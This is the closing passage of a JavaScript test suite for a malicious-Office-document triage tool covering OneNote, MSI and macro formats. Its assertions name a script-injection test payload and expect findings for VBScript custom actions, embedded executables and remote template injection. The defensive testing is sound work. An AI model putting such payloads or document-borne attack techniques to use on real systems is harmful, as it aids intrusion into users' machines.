  ok('OneNote critical finding for exe', o.findings.some((f) => f.severity === 'critical'));
  eq('onenote_embedded payload', run('onenote_embedded', FX['embedded.one'], '1', 'text'), '<script>alert(1)</script>');
}

// ===========================================================================
// 10) MSI
// ===========================================================================
{
  eq('MSI name decoding', decodeMsiStreamName(encodeMsiName('_StringPool', true)), { name: '_StringPool', isTable: true });
  eq('MSI name decoding (odd length, dot)', decodeMsiStreamName(encodeMsiName('Binary.ScriptBin', false)).name, 'Binary.ScriptBin');
  const m = parseMsi(parseCFB(FX['triage.msi']));
  eq('MSI table names', m.tableNames, Object.keys(MSI_SCHEMA));
  for (const t of Object.keys(MSI_SCHEMA)) {
    eq(`MSI table ${t} rows`, m.tables[t].rows.map((r) => r.map((v) => (v === '[binary stream]' ? '[binary]' : v))), MSI_ROWS[t]);
  }
  const ca = decodeCustomActionType(6 | 0x400 | 0x800);
  eq('CustomAction type decode', [ca.category, ca.description, ca.deferredSystem], ['script', 'VBScript stored in the Binary table', true]);
  eq('CustomAction 34+0x40', decodeCustomActionType(98).flags, ['continue on failure (return ignored)']);
  const roles = Object.fromEntries(m.streams.filter((s) => !s.isTable).map((s) => [s.name, s.role]));
  eq('MSI stream roles', [roles['Binary.ScriptBin'], roles['Binary.Payload'], roles['data.cab']], ['Binary table entry', 'Binary table entry', 'embedded cabinet (Media table)']);
  const rep = run('msi_tables', FX['triage.msi']);
  ok('msi_tables report decodes CustomAction', /-> type 3078: VBScript stored in the Binary table \[script\]/.test(rep), rep.slice(0, 600));
  ok('msi_tables single-table dump', /Registry \(1 row/.test(run('msi_tables', FX['triage.msi'], 'Registry')));
  const a = analyzeOfficeFile(FX['triage.msi']);
  ok('MSI findings: script CA and Binary exe', a.findings.some((f) => /custom action RunScript \(script\)/.test(f.title)) && a.findings.some((f) => /Binary stream Binary\.Payload/.test(f.title)));
}

// ===========================================================================
// 11) catalogue contract + robustness of every op
// ===========================================================================
{
  eq('OPS ids', OPS.map((o) => o.id), ['office_analyze', 'ole_streams', 'ole_properties', 'vba_extract', 'vba_triage', 'xlm_macros', 'ole_embedded_objects', 'ooxml_triage', 'rtf_objects', 'onenote_embedded', 'msi_tables']);
  ok('OPS shape', OPS.every((o) => o.category === 'document_analysis' && typeof o.func === 'function' && Array.isArray(o.params) && o.params.every((p) => PARAMS[p])));
  const junk = [enc(''), enc('hello'), Uint8Array.from({ length: 3000 }, (_, i) => (i * 31) & 255), FX['vba_suspicious.doc'].subarray(0, 700), FX['vba_suspicious.docm'].subarray(0, 900), FX['objects.rtf'].subarray(0, 300)];
  let allStrings = true, threw = '';
  for (const o of OPS) for (const j of [...junk, ...Object.values(FX)]) {
    try { const r = o.func(hex(j)); if (typeof r !== 'string' || !r.length) allStrings = false; } catch (e) { threw = o.id + ': ' + e.message; }
  }
  ok('every op returns a string on every input (no throw)', allStrings && !threw, threw);
  const all = run('office_analyze', FX['vba_suspicious.docm']);
  ok('office_analyze summary', /Format:\s+Word Open XML package/.test(all) && /\[HIGH\] Remote template injection/.test(all));
  ok('office_analyze accepts base64 input', /Rich Text Format/.test(OPS[0].func(Buffer.from(FX['objects.rtf']).toString('base64'))));
}

console.log(`\nofficeDocs.test.mjs: ${pass} passed, ${fail} failed`);
process.exit(fail ? 1 : 0);
